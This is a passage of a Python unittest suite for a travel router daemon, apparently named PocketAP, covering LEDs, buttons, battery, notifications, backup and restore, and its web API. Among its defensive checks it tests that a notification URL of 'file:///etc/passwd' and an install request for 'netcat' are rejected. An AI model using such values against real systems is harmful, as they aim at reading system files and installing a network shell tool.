            self.assertEqual(r.files["/sys/class/leds/beaglebone:green:usr2/brightness"], "1")
            self.assertNotIn("/sys/class/leds/beaglebone:green:usr0/trigger", r.files, "Herzschlag bleibt")
            dm.stop()
            self.assertEqual(r.files["/sys/class/leds/beaglebone:green:usr1/trigger"], "mmc0", "alter Zustand zurück")

    def test_button(self):
        with tempfile.TemporaryDirectory() as d:
            dm, r = make(d, ifaceRoles={"wlan1": {"role": "sta", "ssid": "Hotel"}})
            dm.start()
            self.assertEqual(dm.button_pressed(0.3), "rescue")
            self.assertEqual(dm.rescue, "wlan1")
            self.assertEqual(dm.button_pressed(11), "reset")
            self.assertEqual(dm.s["ifaceRoles"], {})
            self.assertFalse(dm.s.update({"buttonGpio": "gpiochip0 26"}))
            self.assertTrue(dm.s.update({"buttonGpio": "1:16"}))

    def test_button_reads_gpiomon(self):
        with tempfile.TemporaryDirectory() as d:
            dm, r = make(d)
            got = []
            dm.button_pressed = got.append

            class P:
                stdout = io.BytesIO(b"1.0 falling gpiochip1 16\n1.1 rising gpiochip1 16\n")
            dm._button_loop(P())
            self.assertEqual(len(got), 1)

    def test_battery(self):
        with tempfile.TemporaryDirectory() as root:
            p = f"{root}/sys/class/power_supply/ups"
            os.makedirs(p)
            for k, v in {"type": "Battery", "capacity": "76", "status": "Discharging", "time_to_empty_now": "5400"}.items():
                with open(f"{p}/{k}", "w") as f:
                    f.write(v + "\n")
            b = hwinfo.power(root)[0]["battery"]
            self.assertEqual(b, {"percent": 76, "status": "Discharging", "minutesEmpty": 90})


class NotifyBackupTest(unittest.TestCase):
    def test_notify(self):
        with tempfile.TemporaryDirectory() as d:
            dm, r = make(d)
            self.assertFalse(dm.notify("x"))
            dm.s.update({"ntfyUrl": "https://ntfy.sh/pocketap-test"})
            seen = []
            dm.notify("Internet weg", opener=lambda req, timeout=0: seen.append(req) or Resp(200))
            self.assertEqual(seen[0].full_url, "https://ntfy.sh/pocketap-test")
            self.assertEqual(seen[0].data, "Internet weg".encode())
            self.assertFalse(dm.s.update({"ntfyUrl": "file:///etc/passwd"}))

    def test_backup_restore_reset(self):
        with tempfile.TemporaryDirectory() as d:
            dm, r = make(d, ssid="Reise", deviceRules=[{"mac": "aa:bb:cc:00:00:01", "block": True}])
            dm._delayed_restart = lambda: None
            dm.s.set_user("max", "max12345", "Max Mustermann")
            dm.save_vpn_config("wireguard", WG)
            b = json.loads(json.dumps(dm.backup()))
            admin = dm.s["adminPassword"]
        with tempfile.TemporaryDirectory() as d2:
            dm2, r2 = make(d2)
            dm2._delayed_restart = lambda: None
            changed = dm2.restore(b)
            self.assertIn("ssid", changed)
            self.assertEqual(dm2.s["ssid"], "Reise")
            self.assertTrue(dm2.s.check_user("max", "max12345"))
            self.assertIn("PrivateKey", r2.files[f"{d2}/state/vpn/pa-wg.conf"])
            self.assertEqual(dm2.s["adminPassword"], admin)
            for bad in ({}, {"pocketap": 2, "settings": {}}, {"pocketap": 1, "settings": {"users": [{"name": "x", "pw": "klartext"}]}}):
                with self.subTest(bad=bad), self.assertRaises(ValueError):
                    dm2.restore(bad)
            old_pp = dm2.s["passphrase"]
            dm2.factory_reset()
            self.assertEqual(dm2.s["ssid"], "PocketAP")
            self.assertEqual(dm2.s["adminPassword"], admin, "Admin-Passwort bleibt")
            self.assertNotEqual(dm2.s["passphrase"], old_pp)
            self.assertEqual(dm2.s["users"], [])
            self.assertNotIn(f"{d2}/state/vpn/pa-wg.conf", r2.files)


class TravelApiTest(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.tmp = tempfile.TemporaryDirectory()
        d = cls.tmp.name
        cls.dm, cls.r = make(d, adminPassword="admin12345")
        cls.dm._delayed_restart = lambda: None
        cls.dm.start()
        cls.srv = web.serve(cls.dm, 0, "::1")
        cls.base = f"http://[::1]:{cls.srv.server_port}"
        cls.cookie = cls.login(cls.base)

    @classmethod
    def tearDownClass(cls):
        cls.srv.shutdown()
        cls.srv.server_close()
        cls.dm.stop()
        cls.tmp.cleanup()

    @staticmethod
    def login(base, ctx=None):
        req = urllib.request.Request(base + "/api/login", data=b'{"user":"admin","password":"admin12345"}', method="POST",
                                     headers={"X-PocketAP": "1", "Content-Type": "application/json"})
        with urllib.request.urlopen(req, context=ctx) as r:
            return r.headers["Set-Cookie"].split(";")[0]

    def call(self, method, path, body=None, base=None, cookie=None, ctx=None):
        data = json.dumps(body).encode() if body is not None else None
        req = urllib.request.Request((base or self.base) + path, data=data, method=method,
                                     headers={"X-PocketAP": "1", "Content-Type": "application/json", "Cookie": cookie or self.cookie})
        try:
            with urllib.request.urlopen(req, context=ctx) as r:
                raw = r.read()
                return r.status, json.loads(raw) if raw[:1] in (b"{", b"[") else raw
        except urllib.error.HTTPError as e:
            return e.code, json.loads(e.read() or b"{}")

    def test_endpoints(self):
        code, t = self.call("GET", "/api/travel")
        self.assertEqual(code, 200)
        for k in ("tools", "remote", "usage", "vpnConfig", "time", "net"):
            self.assertIn(k, t)
        self.assertEqual(self.call("POST", "/api/vpn/config", {"type": "wireguard", "text": "nonsense"})[0], 400)
        self.assertEqual(self.call("POST", "/api/vpn/config", {"type": "wireguard", "text": WG})[0], 200)
        self.assertTrue(self.call("GET", "/api/travel")[1]["vpnConfig"]["wireguard"])
        self.assertEqual(self.call("POST", "/api/time", {"epoch": 5})[0], 400)
        self.assertEqual(self.call("POST", "/api/time", {"epoch": time.time()})[0], 200)
        self.assertEqual(self.call("POST", "/api/packages/install", {"name": "netcat"})[0], 400)
        self.assertEqual(self.call("POST", "/api/notify/test")[0], 400)
        self.assertEqual(self.call("POST", "/api/reset", {})[0], 400, "Werkseinstellung nur mit Bestätigung")
        code, raw = self.call("GET", "/api/backup")
        self.assertEqual(code, 200)
        self.assertEqual(raw["pocketap"], 1)
        self.assertEqual(self.call("POST", "/api/restore", {"x": 1})[0], 400)
        code, n = self.call("POST", "/api/internet/check")
        self.assertIn(n["state"], ("online", "offline", "captive"))

    def test_needs_admin(self):
        for m, p in (("GET", "/api/travel"), ("GET", "/api/backup"), ("POST", "/api/reset"), ("POST", "/api/time")):
            with self.subTest(p=p):
                self.assertEqual(self.call(m, p, {}, cookie="pa=nope")[0], 401)

    @unittest.skipUnless(shutil.which("openssl"), "openssl fehlt")
    def test_https(self):
        with tempfile.TemporaryDirectory() as d:
            s = Settings(f"{d}/settings.json")
            s.update({"adminPassword": "admin12345", "smbEnabled": False, "rnsEnabled": False})
            from pocketapd.runner import Runner
            dm = daemon.Daemon(s, Runner(), f"{d}/run", f"{d}/state", "")
            cert, key = dm.tls_files()
            self.assertEqual(os.stat(key).st_mode & 0o777, 0o600)
            self.assertEqual(dm.tls_files(), (cert, key), "Zertifikat bleibt")
            dm2, _ = make(d)
            http = web.serve(dm2, 0, "::1")
            srv = web.serve(dm2, 0, "::1", tls=(cert, key), sessions=http.sessions)
            try:
                ctx = ssl.create_default_context(cafile=cert)
                ctx.check_hostname = False
                base = f"https://[::1]:{srv.server_port}"
                dm2.s.update({"adminPassword": "admin12345"})
                cookie = self.login(base, ctx)
                code, me = self.call("GET", "/api/me", base=base, cookie=cookie, ctx=ctx)
                self.assertEqual(me["role"], "admin")
                # the same login works on plain HTTP (shared sessions)
                self.assertEqual(self.call("GET", "/api/me", base=f"http://[::1]:{http.server_port}", cookie=cookie)[1]["role"], "admin")
                # a client that never talks TLS does not block the server
                import socket
                idle = socket.create_connection(("::1", srv.server_port))
                self.assertEqual(self.call("GET", "/api/info", base=base, cookie=cookie, ctx=ctx)[0], 200)
                idle.close()
            finally:
                for x in (srv, http):
                    x.shutdown()
                    x.server_close()
